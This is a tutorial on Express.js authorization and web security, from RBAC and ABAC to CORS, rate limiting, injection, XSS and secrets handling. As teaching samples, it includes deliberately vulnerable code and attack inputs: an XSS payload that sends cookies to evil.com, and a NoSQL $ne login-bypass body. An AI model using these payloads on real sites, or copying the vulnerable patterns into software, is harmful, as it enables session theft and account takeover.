# Express Authorization and Security

### Concepts explained step by step, from the basics to advanced

---

## Table of Contents

1. [Authorization basics](#1-authorization-basics)
2. [Role based access control](#2-role-based-access-control)
3. [Ownership checks](#3-ownership-checks)
4. [Attribute based access control](#4-attribute-based-access-control)
5. [Helmet and security headers](#5-helmet-and-security-headers)
6. [CORS](#6-cors)
7. [Rate limiting](#7-rate-limiting)
8. [Input validation and sanitization](#8-input-validation-and-sanitization)
9. [NoSQL injection](#9-nosql-injection)
10. [SQL injection](#10-sql-injection)
11. [Cross-site scripting](#11-cross-site-scripting)
12. [CSRF recap](#12-csrf-recap)
13. [Secrets management](#13-secrets-management)
14. [Other common attacks](#14-other-common-attacks)
15. [OWASP Top 10 mapping](#15-owasp-top-10-mapping)
16. [Security checklist](#16-security-checklist)
17. [A hardened app skeleton](#17-a-hardened-app-skeleton)
18. [Quick Cheat Sheet](#quick-cheat-sheet)
19. [Practice Questions](#practice-questions)

---

## 1. Authorization basics

Authentication answers "who are you?" (notes 12 and 13). **Authorization** answers "what are you allowed to do?". It must be checked on the **server**, on **every request**, for **every resource**. Hiding a button in the UI is not security.

Status codes:

- `401 Unauthorized`: no valid identity.
- `403 Forbidden`: identity known, action not allowed.
- `404 Not Found`: sometimes preferred over 403 to avoid revealing that a resource exists.

Principles:

1. **Deny by default**. Routes are closed unless explicitly opened.
2. **Least privilege**. Grant the minimum needed.
3. **Check at the data layer too**, not just the route.
4. **Centralize** rules so they cannot drift between handlers.

Deny by default in Express: apply auth at the router level, then open exceptions.

```js
app.use('/api/public', publicRouter);          // explicitly public
app.use('/api', authenticate, apiRouter);      // everything else requires login
```

---

## 2. Role based access control

**RBAC** assigns users to roles and roles to permissions.

Simple role check middleware:

```js
export const requireRole = (...roles) => (req, res, next) => {
  if (!req.user) return res.status(401).json({ error: 'Login required' });
  if (!roles.includes(req.user.role)) return res.status(403).json({ error: 'Forbidden' });
  next();
};

app.get('/admin/users', authenticate, requireRole('admin'), listUsers);
app.post('/posts', authenticate, requireRole('author', 'admin'), createPost);
```

Permission based (more flexible than checking role names everywhere):

```js
const PERMISSIONS = {
  admin:  ['user:read', 'user:write', 'post:read', 'post:write', 'post:delete'],
  editor: ['post:read', 'post:write', 'post:delete'],
  user:   ['post:read'],
};

export const can = (permission) => (req, res, next) => {
  const allowed = PERMISSIONS[req.user?.role] ?? [];
  if (!allowed.includes(permission)) return res.status(403).json({ error: 'Forbidden' });
  next();
};

app.delete('/posts/:id', authenticate, can('post:delete'), deletePost);
```

Database design for dynamic roles:

```sql
users(id) --< user_roles(user_id, role_id) >-- roles(id) --< role_permissions(role_id, permission_id) >-- permissions(id)
```

Tips:

- Load roles from your database or fresh token claims; role changes should take effect quickly.
- Keep role count small. If you need conditions ("only their own", "only during business hours"), move to ownership checks or ABAC.
- Never trust a role sent by the client (for example in the request body or a header).
- Separate the admin surface (different router, extra protections like MFA and IP allowlists).

---

## 3. Ownership checks

RBAC says "authors may edit posts". It does not say "authors may edit **only their own** posts". Missing ownership checks cause **IDOR / Broken Object Level Authorization**, the most common API vulnerability: change `/orders/101` to `/orders/102` and read someone else's data.

Vulnerable:

```js
app.get('/orders/:id', authenticate, async (req, res) => {
  const order = await Order.findById(req.params.id);   // any logged in user can read any order
  res.json(order);
});
```

Fix 1: include the owner in the query (best, because it is atomic and cannot be forgotten after the fetch):

```js
app.get('/orders/:id', authenticate, async (req, res) => {
  const order = await Order.findOne({ _id: req.params.id, userId: req.user.id });
  if (!order) return res.status(404).json({ error: 'Not found' }); // 404 hides existence
  res.json(order);
});

// Prisma
await prisma.order.findFirst({ where: { id, userId: req.user.id } });
// SQL
await pool.query('SELECT * FROM orders WHERE id = $1 AND user_id = $2', [id, req.user.id]);
```

Fix 2: fetch then compare (needed when admins may bypass):

```js
async function loadPost(req, res, next) {
  const post = await Post.findById(req.params.id);
  if (!post) return res.status(404).json({ error: 'Not found' });
  const isOwner = post.authorId.toString() === req.user.id;
  if (!isOwner && req.user.role !== 'admin') return res.status(403).json({ error: 'Forbidden' });
  req.post = post;
  next();
}

app.patch('/posts/:id', authenticate, loadPost, async (req, res) => { /* use req.post */ });
```

Related issues:

- **Mass assignment**: never `Model.create(req.body)`. A client could send `{"role":"admin"}` or `{"userId": 1}`. Whitelist fields.

```js
const { title, body } = req.body;
await Post.create({ title, body, authorId: req.user.id });   // owner comes from the session, never from the body
```

- **Use unguessable ids** (UUIDs) as defense in depth, never as the only defense.
- **List endpoints** must be filtered by owner/tenant: `Order.find({ userId })`.
- **Multi-tenant** apps: always scope by tenant id; consider database row-level security (Postgres RLS).
- **Nested resources**: when serving `/projects/:pid/tasks/:tid`, verify the task belongs to the project **and** the user may access the project.

---

## 4. Attribute based access control

**ABAC** decides using attributes of the user, the resource, the action, and the environment. Policies become functions.

```js
// policies.js
export const policies = {
  'post:update': (user, post) =>
    user.role === 'admin' || (post.authorId === user.id && post.status !== 'locked'),

  'post:publish': (user, post) =>
    ['editor', 'admin'].includes(user.role) && post.status === 'review',

  'invoice:view': (user, invoice) =>
    invoice.tenantId === user.tenantId &&
    (user.role === 'finance' || invoice.createdBy === user.id),

  'report:download': (user, _res, ctx) =>
    user.department === 'finance' && ctx.hour >= 8 && ctx.hour < 18,
};

export function authorize(action, getResource) {
  return async (req, res, next) => {
    const policy = policies[action];
    if (!policy) return res.status(500).json({ error: 'No policy' });  // deny by default
    const resource = getResource ? await getResource(req) : undefined;
    if (getResource && !resource) return res.status(404).json({ error: 'Not found' });
    const ok = policy(req.user, resource, { hour: new Date().getHours(), ip: req.ip });
    if (!ok) return res.status(403).json({ error: 'Forbidden' });
    req.resource = resource;
    next();
  };
}

app.patch('/posts/:id',
  authenticate,
  authorize('post:update', (req) => Post.findById(req.params.id)),
  updatePost);
```

Libraries: **CASL** (`@casl/ability`) expresses rules like `can('update', 'Post', { authorId: user.id })` and can convert them to database queries; **Casbin** supports RBAC and ABAC models in config files; policy engines such as OPA or Cedar work for larger systems.

```js
import { AbilityBuilder, createMongoAbility } from '@casl/ability';

export function defineAbilityFor(user) {
  const { can, cannot, build } = new AbilityBuilder(createMongoAbility);
  can('read', 'Post');
  if (user.role === 'admin') can('manage', 'all');
  else can(['update', 'delete'], 'Post', { authorId: user.id });
  cannot('delete', 'Post', { status: 'published' });
  return build();
}

const ability = defineAbilityFor(req.user);
ability.can('update', subject('Post', post)); // true or false
```

Comparison:

| Model     | Decides by                           | Good for                         |
| --------- | ------------------------------------ | -------------------------------- |
| RBAC      | Role                                 | Coarse permissions, admin panels |
| Ownership | Resource owner id                    | User-owned data                  |
| ABAC      | Attributes and context               | Fine-grained, conditional rules  |
| ReBAC     | Relationships (team, folder sharing) | Google Drive style sharing       |

Always write **tests** for policies, especially the negative cases (user A must not access user B's data).

---

## 5. Helmet and security headers

`helmet` sets a collection of protective HTTP response headers.

```bash
npm install helmet
```

```js
import helmet from 'helmet';
app.use(helmet());
app.disable('x-powered-by'); // helmet already removes it
```

Default headers (summarized):

| Header                           | Effect                                                    |
| -------------------------------- | --------------------------------------------------------- |
| `Content-Security-Policy`        | Restricts where scripts, styles, images may load from (XSS defense) |
| `Strict-Transport-Security`      | Forces HTTPS for future visits (HSTS)                     |
| `X-Content-Type-Options: nosniff`| Stops MIME sniffing                                       |
| `X-Frame-Options: SAMEORIGIN` / CSP `frame-ancestors` | Clickjacking protection              |
| `Referrer-Policy`                | Limits referrer leakage                                   |
| `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy` | Isolation from other origins |
| `X-DNS-Prefetch-Control`, `X-Permitted-Cross-Domain-Policies`, `Origin-Agent-Cluster` | Misc hardening |

Check the result:

```bash
curl -I http://localhost:3000
# Content-Security-Policy: default-src 'self';base-uri 'self';font-src 'self' https: data:;...
# Strict-Transport-Security: max-age=31536000; includeSubDomains
# X-Content-Type-Options: nosniff
```

Customize a Content Security Policy:

```js
app.use(helmet({
  contentSecurityPolicy: {
    useDefaults: true,
    directives: {
      'default-src': ["'self'"],
      'script-src': ["'self'", 'https://cdn.example.com'],
      'img-src': ["'self'", 'data:', 'https://images.example.com'],
      'connect-src': ["'self'", 'https://api.example.com'],
      'frame-ancestors': ["'none'"],
      'object-src': ["'none'"],
      'upgrade-insecure-requests': [],
    },
  },
  hsts: { maxAge: 63072000, includeSubDomains: true, preload: true },
  referrerPolicy: { policy: 'strict-origin-when-cross-origin' },
}));
```

CSP with inline scripts: avoid `'unsafe-inline'`. Use a per-request **nonce**:

```js
import crypto from 'node:crypto';

app.use((req, res, next) => {
  res.locals.cspNonce = crypto.randomBytes(16).toString('base64');
  next();
});
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      'script-src': ["'self'", (req, res) => `'nonce-${res.locals.cspNonce}'`],
    },
  },
}));
// <script nonce="<%= cspNonce %>">...</script>
```

Roll out CSP safely with `Content-Security-Policy-Report-Only` and a `report-to` endpoint first. For pure JSON APIs a minimal CSP (`default-src 'none'; frame-ancestors 'none'`) is enough. HSTS: only enable preload once all subdomains support HTTPS.

---

## 6. CORS

The browser's **Same-Origin Policy** blocks JavaScript on `https://app.example.com` from reading responses from `https://api.example.com` (different origin: scheme, host, or port). **CORS** is how a server opts in to sharing. It is enforced by browsers only; `curl` and servers ignore it. It is **not** an authentication mechanism and does not stop CSRF-style sends (the request is still delivered for "simple" requests).

```bash
npm install cors
```

```js
import cors from 'cors';

const allowed = new Set(['https://app.example.com', 'https://admin.example.com']);

app.use(cors({
  origin(origin, cb) {
    // origin is undefined for same-origin and non-browser clients like curl
    if (!origin || allowed.has(origin)) return cb(null, true);
    cb(new Error('Not allowed by CORS'));
  },
  methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: true,          // allow cookies; requires a specific origin, NOT '*'
  maxAge: 600,                // cache preflight for 10 minutes
}));
```

How it works:

- **Simple requests** (GET/POST with basic headers and content types) are sent directly; the browser then checks `Access-Control-Allow-Origin` on the response.
- **Preflighted requests** (JSON bodies, custom headers like `Authorization`, methods like PUT/DELETE) first trigger an `OPTIONS` request:

```
OPTIONS /api/data
Origin: https://app.example.com
Access-Control-Request-Method: DELETE
Access-Control-Request-Headers: authorization

-> 204
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET,POST,PUT,PATCH,DELETE
Access-Control-Allow-Headers: Content-Type,Authorization
Access-Control-Allow-Credentials: true
Vary: Origin
```

Dangerous mistakes:

1. `origin: '*'` together with credentials (browsers refuse it, so developers "fix" it by reflecting any origin).
2. **Reflecting the request origin** without an allowlist: any site can then read authenticated responses.
3. Allowing `null` origin.
4. Loose regex such as `/example\.com/` which also matches `evil-example.com.attacker.net`. Compare exact strings.
5. Forgetting `Vary: Origin` when the response varies by origin (the `cors` package sets it).
6. Using CORS as access control for sensitive data. Authorization must still be checked on the server.

Client side with cookies: `fetch(url, { credentials: 'include' })`. Mount `cors()` before your routes so that `OPTIONS` preflights get answered (and before auth middleware that would reject them).

---

## 7. Rate limiting

Rate limiting protects against brute force, credential stuffing, scraping, and cost-based denial of service.

```bash
npm install express-rate-limit rate-limit-redis
```

```js
import rateLimit from 'express-rate-limit';

// Global baseline
app.use(rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 300,
  standardHeaders: 'draft-7',   // sends RateLimit headers
  legacyHeaders: false,
}));

// Strict on sensitive endpoints
const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 10,
  skipSuccessfulRequests: true,       // only count failures
  message: { error: 'Too many attempts. Try again later.' },
});
app.post('/auth/login', authLimiter, login);
app.post('/auth/forgot-password', authLimiter, forgot);
```

Response when exceeded:

```
HTTP/1.1 429 Too Many Requests
RateLimit-Policy: 10;w=900
RateLimit: limit=10, remaining=0, reset=720
Retry-After: 720
{ "error": "Too many attempts. Try again later." }
```

Production considerations:

- The default store is in memory per process. With several instances use a shared store (Redis) or each instance has its own counter:

```js
import { RedisStore } from 'rate-limit-redis';

const limiter = rateLimit({
  store: new RedisStore({ sendCommand: (...args) => redisClient.sendCommand(args) }),
  windowMs: 60_000, limit: 100,
});
```

- Behind a proxy set `app.set('trust proxy', 1)` or every request appears to come from the proxy's IP, so one user would block everyone. Setting it too permissively lets attackers spoof `X-Forwarded-For`.
- Choose the key wisely: IP for anonymous traffic, user id or API key for authenticated; for login combine IP and username.

```js
rateLimit({ keyGenerator: (req) => req.user?.id ?? req.ip, windowMs: 60_000, limit: 100 });
```

- Add a **slow down** layer (`express-slow-down`) for graceful degradation.
- Limit request size and concurrency too: `express.json({ limit: '100kb' })`, timeouts at the server and proxy.
- Heavy hitters like WAFs, CDNs (Cloudflare), or API gateways handle volumetric attacks better than application code.

---

## 8. Input validation and sanitization

**Never trust input**: body, query, params, headers, cookies, file uploads, and data from other services.

- **Validate**: reject input that does not match the expected shape (type, length, range, format). Prefer **allowlists** over blocklists.
- **Sanitize/normalize**: clean or transform acceptable input (trim, lowercase email).
- **Encode on output**: the right escaping for the destination context (HTML, SQL parameters, shell). This is what actually prevents injection.

Schema validation with Zod:

```bash
npm install zod
```

```js
import { z } from 'zod';

const validate = (schema, where = 'body') => (req, res, next) => {
  const result = schema.safeParse(req[where]);
  if (!result.success) {
    return res.status(400).json({
      error: 'Validation failed',
      details: result.error.issues.map(i => ({ path: i.path.join('.'), message: i.message })),
    });
  }
  // In Express 5 req.query is a getter; store the parsed value elsewhere
  req.valid = { ...(req.valid ?? {}), [where]: result.data };
  next();
};

const createUser = z.object({
  email: z.string().trim().toLowerCase().email().max(254),
  password: z.string().min(12).max(72),
  name: z.string().trim().min(1).max(80),
}).strict();   // reject unknown keys, which also blocks mass assignment

app.post('/users', validate(createUser), (req, res) => {
  const { email, name } = req.valid.body;
  res.status(201).json({ email, name });
});
// POST {"email":"A@X.com","password":"short"} ->
// 400 { "error": "Validation failed", "details": [ { "path": "password", "message": "String must contain at least 12 character(s)" } ] }
```

Other tools: `joi`, `ajv` (JSON Schema), `express-validator`, `valibot`.

Additional hygiene:

- Limit body sizes: `express.json({ limit: '100kb' })`, `express.urlencoded({ extended: false, limit: '100kb' })`.
- Limit array lengths and nesting depth to avoid resource exhaustion.
- Validate `:id` params (integer, UUID, ObjectId).
- Validate file uploads: size limit, allowed MIME type **and** magic bytes, random server-generated filenames, store outside the web root, never execute uploads.

```js
import multer from 'multer';
const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 2 * 1024 * 1024, files: 1 },
  fileFilter: (req, file, cb) => cb(null, ['image/png', 'image/jpeg'].includes(file.mimetype)),
});
```

- **HTTP Parameter Pollution**: `?role=a&role=b` gives an array. Validation should coerce or reject unexpected types.
- **Prototype pollution**: be careful with deep merges of user objects (`__proto__`, `constructor`). Use schema validation with `.strict()`, `Object.create(null)`, or maps; keep libraries updated.
- **ReDoS**: avoid user-influenced complex regular expressions with nested quantifiers.
- **Path traversal**: for `res.sendFile(userInput)` or `fs.readFile`, resolve and check the path stays in the allowed directory:

```js
import path from 'node:path';
const base = path.resolve('uploads');
const target = path.resolve(base, req.params.file);
if (!target.startsWith(base + path.sep)) return res.status(400).end();
```

- **Command injection**: avoid `child_process.exec` with user input; use `execFile` with an argument array.

---

## 9. NoSQL injection

In MongoDB, queries are objects, and attackers can smuggle **operators** in via JSON bodies or `qs`-parsed query strings.

```js
// Vulnerable login
const user = await User.findOne({ email: req.body.email, password: req.body.password });
```

Attack body:

```json
{ "email": "admin@example.com", "password": { "$ne": null } }
```

This becomes `{ password: { $ne: null } }`, true for any password: login bypass. Query strings are similar: `GET /users?role[$ne]=x` (Express 4's default `qs` parser creates the nested object; Express 5's default query parser is `simple`, which does not, but do not rely on that).

Defenses:

1. **Validate types**. Schema validation makes `email` a string.

```js
const { email, password } = loginSchema.parse(req.body); // both strings
```

2. **Cast explicitly**: `User.findOne({ email: String(req.body.email) })`.
3. **Mongoose `strictQuery`** and schemas casting values (an object cannot cast to String, so Mongoose throws a `CastError` in schema-typed fields; with `Mixed` fields it does not).
4. **Strip operator keys** with `express-mongo-sanitize` (note: it mutates `req.query` which is read-only in Express 5; check compatibility, or sanitize with a custom function):

```js
function stripOperators(obj) {
  if (Array.isArray(obj)) return obj.map(stripOperators);
  if (obj && typeof obj === 'object') {
    return Object.fromEntries(
      Object.entries(obj)
        .filter(([k]) => !k.startsWith('$') && !k.includes('.'))
        .map(([k, v]) => [k, stripOperators(v)])
    );
  }
  return obj;
}
req.body = stripOperators(req.body);
```

5. Never build `$where` or run server-side JavaScript from user strings.
6. Do not pass user-supplied objects straight into `find`, `aggregate`, `updateOne`.
7. Never compare passwords in the query; fetch by email and use a hash compare.

---

## 10. SQL injection

Covered in depth in note 11. The rules:

```js
// Vulnerable
await pool.query(`SELECT * FROM users WHERE email = '${email}'`);

// Safe: parameterized
await pool.query('SELECT * FROM users WHERE email = $1', [email]);

// Prisma: tagged template is safe; the Unsafe variants are not
await prisma.$queryRaw`SELECT * FROM users WHERE email = ${email}`;
// await prisma.$queryRawUnsafe(`... ${email}`)   // vulnerable
```

Dynamic identifiers (column names, sort direction) cannot be parameters, so allowlist them:

```js
const sortColumns = { name: 'name', date: 'created_at' };
const col = sortColumns[req.query.sort] ?? 'created_at';
```

Defense in depth: a least-privilege database user (no DDL, no access to other schemas), no verbose SQL errors returned to clients, a WAF as an extra layer, and Postgres row level security for multi-tenant data.

ORMs help but raw fragments, `sequelize.query` with interpolation, and `literal()` can all reintroduce injection.

---

## 11. Cross-site scripting

**XSS**: attacker-controlled data executes as JavaScript in a victim's browser, enabling session theft, actions as the user, and keylogging.

Types:

- **Stored**: payload saved (comment, profile name) and served to others.
- **Reflected**: payload in the URL echoed in the response.
- **DOM-based**: client-side code writes untrusted data into the DOM unsafely (`innerHTML`, `document.write`, `eval`).

Vulnerable:

```js
app.get('/search', (req, res) => {
  res.send(`<h1>Results for ${req.query.q}</h1>`);
});
// /search?q=<script>fetch('https://evil.com?c='+document.cookie)</script>
```

Defenses:

1. **Context-aware output encoding**. Template engines (EJS `<%= %>`, Pug `#{}`, Handlebars `{{ }}`, React JSX) escape by default; the raw variants (`<%- %>`, `!{}`, `{{{ }}}`, `dangerouslySetInnerHTML`) are dangerous.
2. For manual escaping:

```js
import escapeHtml from 'escape-html';
res.send(`<h1>Results for ${escapeHtml(String(req.query.q))}</h1>`);
```

3. **Sanitize rich HTML** (when users may submit formatting) with an allowlist sanitizer such as **DOMPurify** (with jsdom on the server) or `sanitize-html`, never with regexes.

```js
import sanitizeHtml from 'sanitize-html';
const clean = sanitizeHtml(req.body.bio, {
  allowedTags: ['b', 'i', 'em', 'strong', 'a', 'p', 'ul', 'li'],
  allowedAttributes: { a: ['href'] },
  allowedSchemes: ['http', 'https', 'mailto'],   // blocks javascript: URLs
});
```

4. **Content Security Policy** to limit script sources (section 5).
5. **HttpOnly cookies** so injected scripts cannot read session cookies.
6. Return `Content-Type: application/json` for JSON (never HTML), and `X-Content-Type-Options: nosniff`.
7. On the client use `textContent` rather than `innerHTML`; validate URLs (`href` must be `http(s):`).
8. Do not embed JSON into `<script>` tags without escaping `<` (use `JSON.stringify(data).replace(/</g, '\\u003c')`).

Input validation reduces risk but is not the primary XSS defense; **output encoding** is.

---

## 12. CSRF recap

Full coverage is in note 12. Summary for cookie-authenticated apps:

- `SameSite=Lax` (or `Strict`) cookies as the baseline.
- Never perform state changes on GET.
- CSRF tokens (`csrf-sync`, `csrf-csrf`) for forms and cookie-authenticated APIs. Do not use the deprecated `csurf`.
- Verify `Origin` (and `Sec-Fetch-Site`) for unsafe methods.

```js
app.use((req, res, next) => {
  const unsafe = !['GET', 'HEAD', 'OPTIONS'].includes(req.method);
  const site = req.get('sec-fetch-site');           // 'same-origin' | 'same-site' | 'cross-site' | 'none'
  if (unsafe && site && !['same-origin', 'same-site', 'none'].includes(site)) {
    return res.status(403).json({ error: 'Cross-site request blocked' });
  }
  next();
});
```

Bearer-token APIs (header set by your JavaScript) are not affected, but remember XSS protections then matter more.

---

## 13. Secrets management

Secrets: database passwords, JWT/session secrets, API keys, OAuth client secrets, encryption keys.

Rules:

1. **Never commit secrets**. Add `.env` to `.gitignore`; commit a `.env.example` with fake values.
2. Load from the environment (`node --env-file=.env` in dev; the platform's secret store in production).
3. Use a **secrets manager** (AWS Secrets Manager, GCP Secret Manager, HashiCorp Vault, Doppler, 1Password) for production, with access scoped per service.
4. **Different secrets per environment**.
5. **Rotate** regularly and immediately after any suspected leak. Design for rotation (accept an array of verification keys).
6. **Fail fast** if required secrets are missing or weak:

```js
// src/config.js
import { z } from 'zod';

const env = z.object({
  NODE_ENV: z.enum(['development', 'test', 'production']).default('development'),
  DATABASE_URL: z.string().url(),
  SESSION_SECRET: z.string().min(32),
  JWT_SECRET: z.string().min(32),
}).parse(process.env);

export default env; // throws a readable error at boot if something is missing
```

7. **Never log secrets**, tokens, passwords, or full request bodies. Redact (`pino` has `redact: ['req.headers.authorization', 'req.headers.cookie', '*.password']`).
8. **Scan** for leaked secrets: `gitleaks`, `trufflehog`, GitHub secret scanning and push protection. If a secret ever hit git history, rotating it is mandatory (deleting the commit is not enough).
9. Do not bake secrets into Docker images; inject at runtime. Do not pass them via command-line arguments (visible in `ps`).
10. Never send secrets to the browser. Anything in a client bundle (`NEXT_PUBLIC_*`, `VITE_*`) is public.
11. Encrypt sensitive data at rest where needed (AES-256-GCM via `node:crypto`, keys in a KMS).

```js
import crypto from 'node:crypto';

const key = Buffer.from(process.env.DATA_KEY, 'base64');           // 32 bytes
export function encrypt(text) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv('aes-256-gcm', key, iv);
  const enc = Buffer.concat([cipher.update(text, 'utf8'), cipher.final()]);
  return Buffer.concat([iv, cipher.getAuthTag(), enc]).toString('base64');
}
export function decrypt(b64) {
  const buf = Buffer.from(b64, 'base64');
  const decipher = crypto.createDecipheriv('aes-256-gcm', key, buf.subarray(0, 12));
  decipher.setAuthTag(buf.subarray(12, 28));
  return Buffer.concat([decipher.update(buf.subarray(28)), decipher.final()]).toString('utf8');
}
```

---

## 14. Other common attacks

**Error information leakage**: stack traces and SQL errors reveal internals.

```js
app.use((err, req, res, next) => {
  req.log?.error({ err }, 'unhandled');                 // log details server-side
  const status = err.status ?? 500;
  res.status(status).json({
    error: status >= 500 ? 'Internal Server Error' : err.message,
    // never include err.stack in production
  });
});
```

Set `NODE_ENV=production` so Express does not render stack traces in its default handler.

**Open redirect**: validate redirect targets (same-site relative path or an allowlist).

**SSRF** (Server-Side Request Forgery): when the server fetches a user-supplied URL (webhooks, link previews, image import), attackers can target internal services or cloud metadata (`http://169.254.169.254/`). Allowlist hosts and schemes, resolve DNS and block private ranges, disable redirects, apply timeouts, and use network egress controls.

**Clickjacking**: `frame-ancestors 'none'` in CSP (helmet default `SAMEORIGIN`).

**Insecure deserialization / prototype pollution**: avoid `eval`, `new Function`, and unsafe `vm`; keep dependencies updated.

**Timing attacks**: compare secrets with `crypto.timingSafeEqual` (equal-length buffers).

**Dependency risks (supply chain)**:

```bash
npm audit --omit=dev           # known vulnerabilities
npm ci                         # install exactly the lockfile
npm outdated
```

Commit the lockfile, enable Dependabot/Renovate, review new dependencies, consider `npm audit signatures`, and pin versions for critical packages.

**Denial of service**: request body limits, timeouts (`server.headersTimeout`, `server.requestTimeout`), rate limits, pagination caps, avoid synchronous CPU-heavy work on the event loop (use worker threads or queues).

**HTTPS everywhere**: terminate TLS at the proxy, redirect HTTP to HTTPS, HSTS.

**Logging and monitoring**: log authentication events, authorization failures, and validation spikes; alert on anomalies. Do not log sensitive fields.

---

## 15. OWASP Top 10 mapping

The OWASP Top 10 (2021 edition, the current stable list) mapped to Express practices.

| # | Category | What it means | Express and Node mitigations |
| - | -------- | ------------- | ---------------------------- |
| A01 | Broken Access Control | Users act outside their permissions (IDOR, missing role checks, CORS misconfig) | Deny by default, ownership in queries, RBAC/ABAC middleware, no mass assignment, tests for negative cases |
| A02 | Cryptographic Failures | Weak or missing encryption, plaintext secrets, bad hashing | HTTPS and HSTS, argon2id/bcrypt, AES-GCM, secrets in a manager, no sensitive data in JWT or logs |
| A03 | Injection | SQL, NoSQL, command, LDAP, template injection; XSS | Parameterized queries, schema validation, `execFile`, output encoding, CSP, sanitize HTML |
| A04 | Insecure Design | Missing threat modelling and security controls by design | Threat model features, rate limit abuse cases, secure defaults, limits on business flows |
| A05 | Security Misconfiguration | Defaults, verbose errors, open cloud storage, missing headers | Helmet, `NODE_ENV=production`, remove `x-powered-by`, strict CORS, minimal permissions, disable debug endpoints |
| A06 | Vulnerable and Outdated Components | Known-vulnerable dependencies | `npm audit`, Dependabot, lockfile, prune unused packages, update Node LTS |
| A07 | Identification and Authentication Failures | Weak passwords, no brute force protection, session flaws | Strong hashing, rate limiting, MFA, session regeneration, secure cookies, short JWT lifetimes |
| A08 | Software and Data Integrity Failures | Untrusted updates, insecure CI/CD, unsigned data | Lockfiles, verify signatures, protect CI secrets, review dependencies, validate serialized data |
| A09 | Security Logging and Monitoring Failures | Attacks go unnoticed | Structured logs (pino), audit trail, alerts, request ids, do not log secrets |
| A10 | Server-Side Request Forgery | Server fetches attacker-chosen URLs | Allowlist hosts, block private IP ranges, no redirects, egress rules |

The OWASP **API Security Top 10** adds: Broken Object Level Authorization (IDOR), Broken Object Property Level Authorization (excessive data exposure and mass assignment), Unrestricted Resource Consumption (rate limits and pagination caps), and Unrestricted Access to Sensitive Business Flows.

Excessive data exposure example: never return full database rows.

```js
const toPublicUser = ({ id, name, avatar }) => ({ id, name, avatar });
res.json(users.map(toPublicUser));      // no email, passwordHash, role
```

---

## 16. Security checklist

Authentication and sessions

- [ ] Passwords hashed with argon2id or bcrypt (cost 12+)
- [ ] Generic login errors; rate limiting and lockout/throttling on login and reset
- [ ] Session id regenerated on login; cookies `HttpOnly; Secure; SameSite`
- [ ] Short-lived access tokens; refresh tokens rotated and revocable
- [ ] MFA available for sensitive accounts

Authorization

- [ ] Deny by default; auth middleware at router level
- [ ] Ownership/tenant checks in every data query
- [ ] No mass assignment; fields whitelisted
- [ ] Policy tests including negative cases

Input and output

- [ ] Schema validation on body, query, params (`.strict()`)
- [ ] Parameterized SQL; no operator injection in Mongo
- [ ] Output encoding and CSP; HTML sanitized with an allowlist
- [ ] Body size limits; upload restrictions

Transport and headers

- [ ] HTTPS only, HSTS
- [ ] `helmet()` with a tuned CSP
- [ ] CORS allowlist; no wildcard with credentials
- [ ] `trust proxy` configured correctly

Operations

- [ ] Secrets out of git and validated at boot; rotated
- [ ] `NODE_ENV=production`; no stack traces to clients
- [ ] `npm audit` and dependency updates in CI; lockfile committed
- [ ] Least-privilege DB user; backups tested
- [ ] Structured logging without secrets; alerts on auth failures
- [ ] Graceful shutdown, request timeouts, rate limits
- [ ] Run as a non-root user in containers; read-only filesystem when possible

---

## 17. A hardened app skeleton

```js
// src/app.js
import express from 'express';
import helmet from 'helmet';
import cors from 'cors';
import rateLimit from 'express-rate-limit';
import session from 'express-session';
import { RedisStore } from 'connect-redis';
import env from './config.js';
import { redis } from './redis.js';
import { authenticate, can } from './authz.js';
import { validate } from './validate.js';
import { createPost } from './schemas.js';

export const app = express();

app.disable('x-powered-by');
if (env.NODE_ENV === 'production') app.set('trust proxy', 1);

app.use(helmet());
app.use(cors({
  origin: ['https://app.example.com'],
  credentials: true,
}));
app.use(rateLimit({ windowMs: 15 * 60_000, limit: 300, standardHeaders: 'draft-7', legacyHeaders: false }));
app.use(express.json({ limit: '100kb' }));

app.use(session({
  store: new RedisStore({ client: redis }),
  name: env.NODE_ENV === 'production' ? '__Host-sid' : 'sid',
  secret: env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: { httpOnly: true, secure: env.NODE_ENV === 'production', sameSite: 'lax', maxAge: 30 * 60_000 },
}));

// Deny by default below this line
app.get('/health', (req, res) => res.json({ ok: true }));
app.use('/api', authenticate);

app.post('/api/posts', can('post:write'), validate(createPost), async (req, res) => {
  const post = await Post.create({ ...req.valid.body, authorId: req.user.id });
  res.status(201).json(post);
});

app.patch('/api/posts/:id', can('post:write'), validate(createPost.partial()), async (req, res) => {
  const post = await Post.findOneAndUpdate(
    { _id: req.params.id, authorId: req.user.id },          // ownership in the query
    req.valid.body,
    { new: true, runValidators: true }
  );
  if (!post) return res.status(404).json({ error: 'Not found' });
  res.json(post);
});

app.use((req, res) => res.status(404).json({ error: 'Route not found' }));
app.use((err, req, res, next) => {
  console.error(err);
  res.status(err.status ?? 500).json({ error: err.status && err.status < 500 ? err.message : 'Internal Server Error' });
});
```

Order matters: security headers, CORS, rate limit, body parsing, session, authentication, authorization, validation, handler, then error handlers.

---

## Quick Cheat Sheet

```js
app.use(helmet());                                    // security headers
app.use(cors({ origin: [allowlist], credentials: true }));
app.use(rateLimit({ windowMs: 15*60e3, limit: 300 }));
app.use(express.json({ limit: '100kb' }));

requireRole('admin')                                  // RBAC
Model.findOne({ _id, ownerId: req.user.id })          // ownership in the query
schema.strict().parse(req.body)                       // validate and block mass assignment
pool.query('... WHERE id = $1', [id])                 // parameterized SQL
String(req.body.email)                                // block NoSQL operator objects
escapeHtml(x) / sanitizeHtml(x, allowlist)            // XSS
crypto.timingSafeEqual(a, b)                          // secret comparison
```

| Threat               | Primary defense                                   |
| -------------------- | ------------------------------------------------- |
| IDOR                 | Owner/tenant filter in every query                |
| Privilege escalation | Server-side RBAC/ABAC, no role from client        |
| SQL injection        | Parameters and identifier allowlists              |
| NoSQL injection      | Type validation, strip `$` keys                   |
| XSS                  | Output encoding, CSP, HttpOnly cookies            |
| CSRF                 | SameSite, tokens, Origin checks                   |
| Brute force          | Rate limit, throttling, MFA                       |
| Data leak            | Secret manager, redact logs, minimal responses    |
